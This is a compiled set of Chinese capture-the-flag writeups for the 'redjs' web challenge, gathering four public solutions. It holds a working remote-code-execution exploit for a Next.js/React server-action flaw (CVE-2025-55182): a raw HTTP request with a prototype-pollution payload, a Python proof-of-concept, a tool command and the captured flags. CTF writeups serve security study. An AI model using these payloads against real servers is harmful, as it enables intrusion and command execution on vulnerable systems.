---
赛事: 第十九届全国大学生信息安全竞赛（创新实践能力赛）暨第三届“长城杯”网数智安全大赛（防护赛）
年份: 2025
阶段: 初赛（2025-12-28 线上）
题目: redjs
方向: Web安全
来源: c1oudfl0w0.github.io https://c1oudfl0w0.github.io/blog/2025/12/28/CISCN-CCB2025/；luoy.ing（落樱） https://luoy.ing/posts/ciscn-s19-quals-writeup/；chuzoux.top https://chuzoux.top/posts/2025-ccb-ciscn-quals/；cnblogs / Havoc https://www.cnblogs.com/Havoc/articles/19422254
抓取时间: 2026-12-13
完整度: 完整
---

# redjs Web安全 Writeup

## 题面

> 小明在服务器上部署了一个常用的框架，请你帮忙看看是否有问题。

## 公开题解

### 来源：c1oudfl0w0.github.io

> 原文：https://c1oudfl0w0.github.io/blog/2025/12/28/CISCN-CCB2025/

# Redjs

react2shell 秒了

```http
POST /apps HTTP/2.0
Host: eci-2zee0kaqistouenwy4dr.cloudeci1.ichunqiu.com:3000
Next-Action: x
X-Nextjs-Request-Id: b5dce965
user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0) Gecko/20100101 Firefox/146.0
sec-fetch-mode: navigate
cookie: Hm_lvt_2d0601bd28de7d49818249cf35d95943=1757815655
accept-encoding: gzip, deflate, br, zstd
sec-fetch-dest: document
accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
te: trailers
sec-fetch-site: none
sec-fetch-user: ?1
priority: u=0, i
accept-language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad
X-Nextjs-Html-Request-Id: SSTMXm7OJ_g0Ncx6jpQt9
Content-Length: 740

------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="0"

{
  "then": "$1:__proto__:then",
  "status": "resolved_model",
  "reason": -1,
  "value": "{\"then\":\"$B1337\"}",
  "_response": {
    "_prefix": "var res=process.mainModule.require('child_process').execSync('cat /flag',{'timeout':5000}).toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'), {digest:`${res}`});",
    "_chunks": "$Q2",
    "_formData": {
      "get": "$1:constructor:constructor"
    }
  }
}
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="1"

"$@0"
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="2"

[]
------WebKitFormBoundaryx8jO2oVc6SWP3Sad--
```

---

### 来源：luoy.ing（落樱）

> 原文：https://luoy.ing/posts/ciscn-s19-quals-writeup/

## [Web 安全] redjs

Next.js 的 CVE。PoC 改自 [lincemorado97/CVE-2025-55182\_CVE-2025-66478](https://github.com/lincemorado97/CVE-2025-55182_CVE-2025-66478/blob/main/exploit.py)。

```
import requests
import json

BASE_URL = "https://[REDACTED]/"
EXECUTABLE = "cat /flag"
crafted_chunk = {
    "then": "$1:__proto__:then",
    "status": "resolved_model",
    "reason": -1,
    "value": '{"then": "$B0"}',
    "_response": {
        "_prefix": f"var res = process.mainModule.require('child_process').execSync('{EXECUTABLE}',{{'timeout':5000}}).toString().trim(); throw Object.assign(new Error('NEXT_REDIRECT'), {{digest:`${{res}}`}});",
        "_formData": {
            "get": "$1:constructor:constructor",
        },
    },
}
files = {
    "0": (None, json.dumps(crafted_chunk)),
    "1": (None, '"$@0"'),
}
headers = {"Next-Action": "x"}

res = requests.post(BASE_URL, files=files, headers=headers, timeout=10)
print(res.text)
```

### 来源：chuzoux.top

> 原文：https://chuzoux.top/posts/2025-ccb-ciscn-quals/

### redjs | 720[#](#redjs--720)

> 小明在服务器上部署了一个常用的框架，请你帮忙看看是否有问题。

#### 第一步：分析得到框架版本找到CVE[#](#第一步分析得到框架版本找到cve)

打开网站发现大大的nextjs 发现网站存在 CVE-2025-55182 漏洞

#### 第二部：利用工具进行rce获取flag[#](#第二部利用工具进行rce获取flag)

[sangleshubham

/

React-Security-CVE-2025-55182-Exploit

Waiting for api.github.com...

00K

0K

0K

Waiting...](https://github.com/sangleshubham/React-Security-CVE-2025-55182-Exploit)

Terminal window

```
1node .\react2shell.js url "cat /flag"
```

![image](https://chuzoux.top/_astro/23429f108fe58f5d28c86406f6f66212.DRrYlmJa.png)

直接得到flag

```
1flag{6e53a51c-286d-47e9-924f-c605be8ad31b}
```

### 来源：cnblogs / Havoc

> 原文：https://www.cnblogs.com/Havoc/articles/19422254

## *redjs*

> 小明在服务器上部署了一个常用的框架，请你帮忙看看是否有问题。

进去题目会发现一个大大的Next标志，大胆猜测一下是最近很火的CVE，掏出`Next.js ExploitTool`一把梭
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260106172842997-1703569044.png)

```
flag{ca52bc54-e7c5-4277-ba4c-ac0e4ead5e93}
```

